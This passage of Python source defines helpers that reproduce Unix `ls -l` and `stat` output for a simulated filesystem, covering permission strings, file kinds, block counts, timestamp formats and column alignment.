    return "x" if mode & x_bit else "-"


def _fmt_mode(mode: int, is_dir: bool) -> str:
    """``-rwxr-xr-x`` style string from an octal int, including the
    setuid/setgid/sticky bits (`s`/`S` on owner/group, `t`/`T` on other)."""
    bits = [
        "r" if mode & 0o400 else "-",
        "w" if mode & 0o200 else "-",
        _exec_char(mode, 0o100, 0o4000, "s", "S"),
        "r" if mode & 0o040 else "-",
        "w" if mode & 0o020 else "-",
        _exec_char(mode, 0o010, 0o2000, "s", "S"),
        "r" if mode & 0o004 else "-",
        "w" if mode & 0o002 else "-",
        _exec_char(mode, 0o001, 0o1000, "t", "T"),
    ]
    kind = "d" if is_dir else {_S_IFLNK: "l", _S_IFCHR: "c", _S_IFBLK: "b",
                               0o010000: "p", 0o140000: "s"}.get(mode & 0o170000, "-")
    return kind + "".join(bits)


def _now() -> datetime:
    return datetime.now(timezone.utc)


def _ls_key(name: str) -> tuple:
    """Sort order of `ls` under en_US.UTF-8: case-insensitive, leading dots ignored."""
    return (name.lstrip(".").lower(), name)


def _size(n: Inode) -> int:
    if n.size is not None:
        return n.size
    return 4096 if n.is_dir else len(n.content.encode())


def _file_kind(n: Inode, size: int) -> str:
    fmt = n.mode & 0o170000
    if n.is_dir:
        return "directory"
    if fmt == _S_IFLNK:
        return "symbolic link"
    if fmt == _S_IFCHR:
        return "character special file"
    if fmt == _S_IFBLK:
        return "block special file"
    return "regular empty file" if size == 0 else "regular file"


def _blocks(n: Inode) -> int:
    """1K blocks `ls -s` / `ls -l`'s total counts for an inode (4K allocation)."""
    size = _size(n)
    return 0 if size == 0 or n.target is not None or n.rdev is not None else -(-size // 4096) * 4


def _ls_time(t: datetime) -> str:
    """`Dec  4 06:27` for recent files, `Oct 15  2021` once older than ~6 months."""
    age = persona.now() - t
    if age > timedelta(days=182) or age < timedelta(hours=-1):
        return f"{t:%b} {t.day:2d}  {t.year}"
    return f"{t:%b} {t.day:2d} {t:%H:%M}"


def _stat_time(t: datetime, key: str) -> str:
    """`2026-12-04 06:27:05.123456789 +0000` (nanoseconds, as ext4 stores them)."""
    ns = t.microsecond * 1000 + persona.jitter(key, 1000)
    return f"{t:%Y-%m-%d %H:%M:%S}.{ns:09d} +0000"


def _align(rows: list[tuple]) -> list[str]:
    """Format `ls -l` rows the way ls does: owner/group left-, sizes right-aligned."""
    w_link = max(len(str(r[1])) for r in rows)
    w_user = max(len(r[2]) for r in rows)
    w_group = max(len(r[3]) for r in rows)
    w_size = max(len(str(r[4])) for r in rows)
    return [
        f"{r[0]} {r[1]:>{w_link}} {r[2]:<{w_user}} {r[3]:<{w_group}} {str(r[4]):>{w_size}} {r[5]} {r[6]}"
        for r in rows
    ]
